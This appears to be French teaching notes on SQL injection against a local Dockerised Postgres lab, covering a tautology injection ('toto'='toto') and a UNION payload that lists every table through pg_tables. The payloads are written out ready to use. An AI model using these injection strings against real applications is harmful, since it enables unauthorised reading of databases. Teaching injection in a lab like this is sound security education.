# Exemple injection SQL

```java
String query = "SELECT * FROM accounts WHERE custID='' OR 'toto' = 'toto'";
```

Pour tester, quelques commandes pour créer une instance postgres

```bash
docker run --name bdd --rm -d -e POSTGRES_PASSWORD=password postgres:latest
docker exec -it bdd psql -h localhost -U postgres
```
## Initialisation de la bdd

```bash
docker cp gameboards.sql bdd:/tmp/
docker exec bdd psql -h localhost -U postgres -f /tmp/gameboards.sql
```

## Attaque par neutralisation conditions




## Attaque modification comportement

En SQL

```sql
create database test_injection;
create table accounts (custId serial primary key, username text);
insert into accounts (username) values ('user1'),('user2'),('gael');
```

Illustration de l'injection

```sql
select * from accounts where custid = 0 or 'toto'='toto';
```

## Attaque par UNION

Utiliser l'opérateur UNION pour modifier la requête SQL de base qui affiche les jeux qui ont pour titre 'dominion'

```sql
select title, nb_players from gameboards where title = 'dominion';
```

Modifier le texte `dominion` fourni pour détourner la requête SQL afin que cette dernière renvoie la liste de toutes les tables de la base de données.

Pour rappel, la requête de base pour récupérer toutes les tables :

```sql
select tablename from pg_tables;
```

```sql
select title, nb_players from gameboards where title = '' UNION select tablename, null FROM pg_tables     ;--'';
```

En résumé, à la place de dominion `dominion`, il faut écrire `' UNION select tablename, null FROM pg_tables     ;--`